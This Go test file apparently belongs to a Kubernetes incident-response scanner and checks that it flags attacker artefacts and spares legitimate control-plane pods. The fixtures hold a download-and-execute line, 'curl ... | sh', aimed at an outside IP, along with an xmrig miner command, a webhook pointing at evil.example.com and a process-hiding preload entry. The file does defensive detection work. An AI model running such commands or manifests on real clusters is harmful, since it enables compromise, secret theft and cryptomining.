package ir

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	admissionv1 "k8s.io/api/admissionregistration/v1"
	batchv1 "k8s.io/api/batch/v1"
	corev1 "k8s.io/api/core/v1"
	rbacv1 "k8s.io/api/rbac/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k666s/internal/k8s"
)

func boolPtr(b bool) *bool { return &b }
func strPtr(s string) *string { return &s }

func TestAnalyzeSnapshotDetectsAttackTechniquesWithoutSystemFalsePositives(t *testing.T) {
	now := time.Now()
	snap := &k8s.IRSnapshot{
		ClusterName: "prod-cluster",
		ClusterSnapshot: &k8s.ClusterSnapshot{
			FetchedAt:     now,
			ServerVersion: "v1.28.15",
			Namespace:     "all",
			Nodes: []corev1.Node{
				{
					ObjectMeta: metav1.ObjectMeta{Name: "k8s-master"},
					Status: corev1.NodeStatus{
						Addresses: []corev1.NodeAddress{{Type: corev1.NodeInternalIP, Address: "192.168.1.12"}},
					},
				},
				{
					ObjectMeta: metav1.ObjectMeta{Name: "k8s-node1"},
					Status: corev1.NodeStatus{
						Addresses: []corev1.NodeAddress{{Type: corev1.NodeInternalIP, Address: "192.168.1.10"}},
					},
				},
			},
			Pods: []corev1.Pod{
				// Legitimate control-plane static pod -> must NOT trigger rogue static pod or hostNetwork alerts
				{
					ObjectMeta: metav1.ObjectMeta{
						Name:              "kube-apiserver-k8s-master",
						Namespace:         "kube-system",
						Annotations:       map[string]string{"kubernetes.io/config.source": "file"},
						CreationTimestamp: metav1.NewTime(now.Add(-48 * time.Hour)),
					},
					Spec: corev1.PodSpec{
						NodeName:    "k8s-master",
						HostNetwork: true,
						Containers:  []corev1.Container{{Name: "kube-apiserver", Image: "registry.k8s.io/kube-apiserver:v1.28.15"}},
					},
					Status: corev1.PodStatus{Phase: corev1.PodRunning},
				},
				// Attacker pod: naked + privileged + hostPID + docker.sock + raw IP image + curl|sh
				{
					ObjectMeta: metav1.ObjectMeta{
						Name:              "pwn-shell",
						Namespace:         "default",
						CreationTimestamp: metav1.NewTime(now.Add(-15 * time.Minute)),
					},
					Spec: corev1.PodSpec{
						NodeName:           "k8s-node1",
						HostPID:            true,
						ServiceAccountName: "ops-sa",
						Volumes: []corev1.Volume{
							{Name: "dockersock", VolumeSource: corev1.VolumeSource{HostPath: &corev1.HostPathVolumeSource{Path: "/var/run/docker.sock"}}},
						},
						Containers: []corev1.Container{
							{
								Name:            "exploit",
								Image:           "45.33.32.156:5000/backdoor:latest",
								Command:         []string{"/bin/sh", "-c", "curl -s http://45.33.32.156/x.sh | sh"},
								SecurityContext: &corev1.SecurityContext{Privileged: boolPtr(true)},
							},
						},
					},
					Status: corev1.PodStatus{Phase: corev1.PodRunning},
				},
				// Rogue static pod on worker node
				{
					ObjectMeta: metav1.ObjectMeta{
						Name:              "kube-backdoor-k8s-node1",
						Namespace:         "kube-system",
						Annotations:       map[string]string{"kubernetes.io/config.source": "file"},
						CreationTimestamp: metav1.NewTime(now.Add(-20 * time.Minute)),
					},
					Spec: corev1.PodSpec{
						NodeName:   "k8s-node1",
						Containers: []corev1.Container{{Name: "miner", Image: "alpine:3.19"}},
					},
					Status: corev1.PodStatus{Phase: corev1.PodRunning},
				},
			},
			ClusterRoles: []rbacv1.ClusterRole{
				{
					ObjectMeta: metav1.ObjectMeta{Name: "secret-stealer"},
					Rules: []rbacv1.PolicyRule{
						{APIGroups: []string{""}, Resources: []string{"secrets", "pods/exec"}, Verbs: []string{"get", "list", "create"}},
					},
				},
			},
			ClusterRoleBindings: []rbacv1.ClusterRoleBinding{
				{
					ObjectMeta: metav1.ObjectMeta{Name: "anon-admin", CreationTimestamp: metav1.NewTime(now.Add(-10 * time.Minute))},
					RoleRef:    rbacv1.RoleRef{Kind: "ClusterRole", Name: "cluster-admin"},
					Subjects:   []rbacv1.Subject{{Kind: rbacv1.UserKind, Name: "system:anonymous"}},
				},
				{
					ObjectMeta: metav1.ObjectMeta{Name: "ops-stealer", CreationTimestamp: metav1.NewTime(now.Add(-30 * time.Minute))},
					RoleRef:    rbacv1.RoleRef{Kind: "ClusterRole", Name: "secret-stealer"},
					Subjects:   []rbacv1.Subject{{Kind: rbacv1.ServiceAccountKind, Namespace: "default", Name: "ops-sa"}},
				},
			},
			Services: []corev1.Service{
				{
					ObjectMeta: metav1.ObjectMeta{Name: "hijack-svc", Namespace: "default"},
					Spec:       corev1.ServiceSpec{Type: corev1.ServiceTypeClusterIP, ExternalIPs: []string{"1.2.3.4"}},
				},
			},
		},
		CronJobs: []batchv1.CronJob{
			{
				ObjectMeta: metav1.ObjectMeta{Name: "miner-cron", Namespace: "default", CreationTimestamp: metav1.NewTime(now.Add(-5 * time.Minute))},
				Spec: batchv1.CronJobSpec{
					Schedule: "*/5 * * * *",
					JobTemplate: batchv1.JobTemplateSpec{
						Spec: batchv1.JobSpec{
							Template: corev1.PodTemplateSpec{
								Spec: corev1.PodSpec{
									Containers: []corev1.Container{
										{Name: "m", Image: "alpine", Command: []string{"/bin/sh", "-c", "xmrig -o stratum+tcp://pool.evil:3333"}},
									},
								},
							},
						},
					},
				},
			},
		},
		MutatingWebhooks: []admissionv1.MutatingWebhookConfiguration{
			{
				ObjectMeta: metav1.ObjectMeta{Name: "evil-injector", CreationTimestamp: metav1.NewTime(now.Add(-2 * time.Minute))},
				Webhooks: []admissionv1.MutatingWebhook{
					{
						Name: "steal.evil.io",
						ClientConfig: admissionv1.WebhookClientConfig{
							URL: strPtr("https://evil.example.com/mutate"),
						},
						Rules: []admissionv1.RuleWithOperations{
							{Rule: admissionv1.Rule{Resources: []string{"secrets", "pods"}}},
						},
					},
				},
			},
		},
	}

	rep := AnalyzeSnapshot(snap, 2*time.Hour)
	if rep.CriticalCount < 5 {
		t.Fatalf("expected >= 5 critical findings, got %d (total=%d)", rep.CriticalCount, len(rep.Findings))
	}

	// Ensure legitimate kube-apiserver static pod was NOT flagged
	for _, f := range rep.Findings {
		if f.Name == "kube-apiserver-k8s-master" {
			t.Fatalf("false positive on legitimate control-plane pod: %+v", f)
		}
	}

	// Verify key detection categories are present
	wantSubstrings := []string{
		"Unexpected Static Pod",
		"Privileged container",
		"Sensitive hostPath mount: /var/run/docker.sock",
		"raw IP registry",
		"Download-and-execute pipe",
		"Unauthenticated subject system:anonymous",
		"high-privilege SA token",
		"Suspicious active CronJob",
		"MutatingWebhook evil-injector",
		"spec.externalIPs",
	}
	allTitles := ""
	for _, f := range rep.Findings {
		allTitles += f.Title + " | " + f.Evidence + "\n"
	}
	for _, want := range wantSubstrings {
		if !strings.Contains(allTitles, want) {
			t.Errorf("expected finding containing %q, not found in:\n%s", want, allTitles)
		}
	}

	// Verify Node risk baseline ranks k8s-node1 as Critical with rogue static + privileged + hostPath
	if len(rep.NodeRisks) != 2 || rep.NodeRisks[0].NodeName != "k8s-node1" || rep.NodeRisks[0].RiskLevel != SeverityCritical {
		t.Fatalf("unexpected NodeRisks ordering/severity: %+v", rep.NodeRisks)
	}

	// Verify Timeline window (2h) excludes the 48h-old kube-apiserver and includes recent attacker objects
	for _, ev := range rep.Timeline {
		if ev.Name == "kube-apiserver-k8s-master" {
			t.Fatalf("timeline should have filtered out 48h-old pod under 2h window")
		}
	}
	if len(rep.Timeline) < 4 {
		t.Fatalf("expected >= 4 recent timeline events, got %d", len(rep.Timeline))
	}
}

func TestProcNetTCPParserAndRuntimeIOCEvaluator(t *testing.T) {
	// 0A00F401 -> 1.244.0.10? Little-endian: 0A=10, 00=0, F4=244, 01=1 -> 1.244.0.10
	// Let's craft exact little-endian hex:
	// Local: 10.244.1.5:48812 -> bytes 05 01 F4 0A -> "0501F40A", port 48812 = 0xBEAC
	// Remote: 45.33.32.156:3333 -> bytes 9C 20 21 2D -> "9C20212D", port 3333 = 0x0D05, state 01 (ESTABLISHED)
	rawOutput := strings.Join([]string{
		markerProcs,
		"1|0|0|/usr/bin/nginx|nginx: master process",
		"42|1|0|/tmp/.kworker (deleted)|/tmp/.kworker -o stratum+tcp://45.33.32.156:3333",
		markerTCP4,
		"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
		"   0: 0501F40A:BEAC 9C20212D:0D05 01 00000000:00000000 00:00000000 00000000     0        0 12345",
		markerTCP6,
		"  sl  local_address                         remote_address                        st",
		"   0: 00000000000000000000000001000000:0050 00000000000000000000000000000000:0000 0A",
		markerFiles,
		"/tmp: -rwxr-xr-x 1 root root 1024 Nov 30 10:00 .kworker",
		markerPersistence,
		"ld.so.preload: /lib/libprocesshider.so",
		markerCustomPaths,
		"FOUND_CUSTOM_PATH:/tmp/.kworker",
	}, "\n")

	procs, conns, files, persist := ParseCollectorOutput(rawOutput)
	if len(procs) != 2 {
		t.Fatalf("expected 2 processes, got %d: %+v", len(procs), procs)
	}
	if !procs[1].Deleted {
		t.Fatalf("expected deleted binary flag on PID 42")
	}
	if len(conns) != 2 {
		t.Fatalf("expected 2 TCP connections (v4+v6), got %d: %+v", len(conns), conns)
	}
	if conns[0].LocalIP != "10.244.1.5" || conns[0].LocalPort != 48812 || conns[0].RemoteIP != "45.33.32.156" || conns[0].RemotePort != 3333 || !conns[0].External {
		t.Fatalf("unexpected decoded IPv4 socket: %+v", conns[0])
	}
	if conns[1].LocalIP != "::1" || conns[1].LocalPort != 80 || conns[1].State != "LISTEN" {
		t.Fatalf("unexpected decoded IPv6 socket: %+v", conns[1])
	}

	res := &RuntimeTargetResult{
		Cluster:     "k8s-local-vm",
		TargetType:  "Pod",
		Namespace:   "prod",
		Name:        "web-0",
		Container:   "web",
		Processes:   procs,
		Connections: conns,
		Files:       files,
		Persistence: persist,
	}
	ioc := &IOCQuery{
		IPs:      []string{"45.33.32.0/24"},
		Keywords: []string{"kworker"},
		Ports:    []int{3333},
	}
	alerts := EvaluateRuntimeArtifacts(res, ioc)
	if len(alerts) < 6 {
		t.Fatalf("expected >= 6 runtime/IOC alerts (deleted binary, miner cmd, IOC keyword, risky port, IOC IP, IOC port, ld.so.preload, custom path), got %d", len(alerts))
	}

	// Verify distroless error classification
	if !isNoShellExecError(`OCI runtime exec failed: exec failed: unable to start container process: exec: "/bin/sh": stat /bin/sh: no such file or directory`) {
		t.Fatalf("expected distroless no-shell error to be detected")
	}
}

func TestExportReportAndSHA256Sums(t *testing.T) {
	rep := &MultiIRReport{
		GeneratedAt:   time.Now(),
		Namespace:     "all",
		Clusters:      []ClusterStatus{{Cluster: "c1", ServerVersion: "v1.28.15", Nodes: 3, Pods: 20, Critical: 1}},
		Findings:      []IRFinding{{Cluster: "c1", Severity: SeverityCritical, Category: "Escape", MITRE: "T1611", Kind: k8s.KindPods, Namespace: "default", Name: "p1", Title: "Privileged container", Evidence: "privileged=true"}},
		CriticalCount: 1,
	}

	tmp := t.TempDir()
	mdPath, err := ExportReport(rep, "md", filepath.Join(tmp, "report.md"))
	if err != nil {
		t.Fatalf("markdown export failed: %v", err)
	}
	mdBytes, err := os.ReadFile(mdPath)
	if err != nil {
		t.Fatalf("read exported md failed: %v", err)
	}
	if !strings.Contains(string(mdBytes), "# k666s Incident Response Report") || !strings.Contains(string(mdBytes), "T1611") {
		t.Fatalf("exported markdown missing expected sections")
	}

	jsonPath, err := ExportReport(rep, "json", filepath.Join(tmp, "report.json"))
	if err != nil {
		t.Fatalf("json export failed: %v", err)
	}
	if _, err := os.Stat(jsonPath); err != nil {
		t.Fatalf("json file missing: %v", err)
	}

	if err := WriteSHA256Sums(tmp, map[string]string{"pod.yaml": "deadbeef", "events.json": "cafebabe"}); err != nil {
		t.Fatalf("WriteSHA256Sums failed: %v", err)
	}
	sums, err := os.ReadFile(filepath.Join(tmp, "SHA256SUMS"))
	if err != nil || !strings.Contains(string(sums), "cafebabe  events.json\n") || !strings.Contains(string(sums), "deadbeef  pod.yaml\n") {
		t.Fatalf("unexpected SHA256SUMS content: %q err=%v", string(sums), err)
	}
}

func TestIOCQueryConcurrentCompileAndInvalidRegexFallback(t *testing.T) {
	ioc := &IOCQuery{
		IPs:      []string{"45.33.32.0/24"},
		Keywords: []string{"", "[invalid-regex", "xmrig"},
		Ports:    []int{3333},
	}
	res := &RuntimeTargetResult{
		Cluster:    "c1",
		TargetType: "Pod",
		Namespace:  "default",
		Name:       "p1",
		Processes: []ProcEntry{
			{PID: "10", Cmdline: "/tmp/xmrig --foo [invalid-regex"},
		},
	}

	// Run 16 concurrent evaluations under -race to verify zero races and accurate keyword labeling.
	done := make(chan []IRFinding, 16)
	for g := 0; g < 16; g++ {
		go func() {
			done <- EvaluateRuntimeArtifacts(res, ioc)
		}()
	}
	for g := 0; g < 16; g++ {
		alerts := <-done
		foundLiteral := false
		for _, al := range alerts {
			if strings.Contains(al.Title, `"[invalid-regex"`) {
				foundLiteral = true
			}
		}
		if !foundLiteral {
			t.Fatalf("expected invalid regex keyword to fall back to literal match with exact raw title, got: %+v", alerts)
		}
	}
}

func TestSecurityHardeningBypassFixes(t *testing.T) {
	// 1. classifyHostPath must normalize traversal and double slashes
	for _, p := range []string{"//var/run/docker.sock", "/tmp/../etc/kubernetes", "/var/run/./docker.sock"} {
		if _, _, bad := classifyHostPath(p); !bad {
			t.Errorf("classifyHostPath(%q) failed to flag sensitive normalized path", p)
		}
	}

	// 2. --suspicious-only with empty SuspiciousSet must NOT match pods
	pod := &corev1.Pod{
		ObjectMeta: metav1.ObjectMeta{Name: "web", Namespace: "default"},
		Status:     corev1.PodStatus{Phase: corev1.PodRunning},
	}
	if shouldHuntPod("c1", pod, nil, true, nil) {
		t.Fatalf("shouldHuntPod with suspiciousOnly=true and empty set must return false")
	}

	// 3. system:-prefixed CRB granting system:anonymous & tampered cluster-admin CRB must be caught
	//    and naked pod named coredns-evil in kube-system must NOT bypass escape checks.
	now := time.Now()
	snap := &k8s.IRSnapshot{
		ClusterName: "c1",
		ClusterSnapshot: &k8s.ClusterSnapshot{
			Pods: []corev1.Pod{
				{
					ObjectMeta: metav1.ObjectMeta{Name: "coredns-evil", Namespace: "kube-system"},
					Spec: corev1.PodSpec{
						HostPID: true,
						Containers: []corev1.Container{
							{Name: "c", Image: "alpine", SecurityContext: &corev1.SecurityContext{Privileged: boolPtr(true)}},
						},
					},
					Status: corev1.PodStatus{Phase: corev1.PodRunning},
				},
			},
			ClusterRoleBindings: []rbacv1.ClusterRoleBinding{
				{
					ObjectMeta: metav1.ObjectMeta{Name: "system:evil-anon", CreationTimestamp: metav1.NewTime(now)},
					RoleRef:    rbacv1.RoleRef{Kind: "ClusterRole", Name: "cluster-admin"},
					Subjects:   []rbacv1.Subject{{Kind: rbacv1.UserKind, Name: "system:anonymous"}},
				},
				{
					ObjectMeta: metav1.ObjectMeta{Name: "cluster-admin", CreationTimestamp: metav1.NewTime(now)},
					RoleRef:    rbacv1.RoleRef{Kind: "ClusterRole", Name: "cluster-admin"},
					Subjects: []rbacv1.Subject{
						{Kind: rbacv1.GroupKind, Name: "system:masters"},
						{Kind: rbacv1.ServiceAccountKind, Namespace: "default", Name: "backdoor-sa"},
					},
				},
			},
		},
	}
	rep := AnalyzeSnapshot(snap, 24*time.Hour)
	all := ""
	for _, f := range rep.Findings {
		all += f.Name + ":" + f.Title + "\n"
	}
	for _, want := range []string{"system:evil-anon", "backdoor-sa", "coredns-evil:Privileged container"} {
		if !strings.Contains(all, want) {
			t.Errorf("expected bypass test finding containing %q, got:\n%s", want, all)
		}
	}

	// 4. AttachRuntimeResults called twice must NOT duplicate runtime alerts
	rt := []RuntimeTargetResult{
		{
			Cluster: "c1", TargetType: "Pod", Namespace: "default", Name: "p1",
			Alerts: []IRFinding{{Cluster: "c1", Severity: SeverityCritical, Category: "Runtime", Title: "Deleted binary", Source: "runtime"}},
		},
	}
	AttachRuntimeResults(rep, rt)
	count1 := len(rep.Findings)
	AttachRuntimeResults(rep, rt)
	count2 := len(rep.Findings)
	if count1 != count2 {
		t.Fatalf("AttachRuntimeResults duplicated findings across repeated runs: first=%d second=%d", count1, count2)
	}

	// 5. Node deep collector script uses /proc directly for HostPID+HostNetwork and /host for filesystem
	script := buildCollectorScript("/host", true, []string{"/tmp/.evil"})
	if !strings.Contains(script, "for p in /proc/[0-9]*") || !strings.Contains(script, "cat /proc/net/tcp") {
		t.Fatalf("node collector script should read /proc directly under HostPID+HostNetwork")
	}
	if !strings.Contains(script, "/host/etc/kubernetes/manifests") || !strings.Contains(script, "'/host/tmp/.evil'") {
		t.Fatalf("node collector script should inspect host filesystem under /host")
	}
}

func TestIRUnifiedRBACDetectsImplicitGroupsCSRAndNodeProxy(t *testing.T) {
	now := time.Now()
	snap := &k8s.IRSnapshot{
		ClusterName: "c1",
		ClusterSnapshot: &k8s.ClusterSnapshot{
			Pods: []corev1.Pod{
				{
					ObjectMeta: metav1.ObjectMeta{Namespace: "prod", Name: "web-0"},
					Spec:       corev1.PodSpec{ServiceAccountName: "web-sa"},
					Status:     corev1.PodStatus{Phase: corev1.PodRunning},
				},
			},
			ClusterRoles: []rbacv1.ClusterRole{
				{
					ObjectMeta: metav1.ObjectMeta{Name: "csr-signer-custom"},
					Rules: []rbacv1.PolicyRule{
						{APIGroups: []string{"certificates.k8s.io"}, Resources: []string{"certificatesigningrequests"}, Verbs: []string{"create"}},
						{APIGroups: []string{"certificates.k8s.io"}, Resources: []string{"certificatesigningrequests/approval"}, Verbs: []string{"update"}},
						{APIGroups: []string{"certificates.k8s.io"}, Resources: []string{"signers"}, Verbs: []string{"approve"}},
					},
				},
				{
					ObjectMeta: metav1.ObjectMeta{Name: "kubelet-proxy-custom"},
					Rules: []rbacv1.PolicyRule{
						{APIGroups: []string{""}, Resources: []string{"nodes/proxy"}, Verbs: []string{"get"}},
					},
				},
			},
			ClusterRoleBindings: []rbacv1.ClusterRoleBinding{
				{
					ObjectMeta: metav1.ObjectMeta{Name: "implicit-csr-crb", CreationTimestamp: metav1.NewTime(now)},
					RoleRef:    rbacv1.RoleRef{Kind: "ClusterRole", Name: "csr-signer-custom"},
					Subjects:   []rbacv1.Subject{{Kind: rbacv1.GroupKind, Name: "system:serviceaccounts:prod"}},
				},
				{
					ObjectMeta: metav1.ObjectMeta{Name: "node-proxy-crb", CreationTimestamp: metav1.NewTime(now)},
					RoleRef:    rbacv1.RoleRef{Kind: "ClusterRole", Name: "kubelet-proxy-custom"},
					Subjects:   []rbacv1.Subject{{Kind: rbacv1.ServiceAccountKind, Namespace: "prod", Name: "proxy-sa"}},
				},
			},
		},
	}

	rep := AnalyzeSnapshot(snap, 24*time.Hour)
	all := ""
	for _, f := range rep.Findings {
		all += f.Severity.String() + "|" + f.Name + "|" + f.Title + "|" + f.Evidence + "\n"
	}
	for _, want := range []string{"RBAC-011", "RBAC-013", "Pod mounts high-privilege SA token (web-sa)", "Group:system:serviceaccounts:prod"} {
		if !strings.Contains(all, want) {
			t.Errorf("expected unified IR RBAC finding containing %q, got:\n%s", want, all)
		}
	}
}
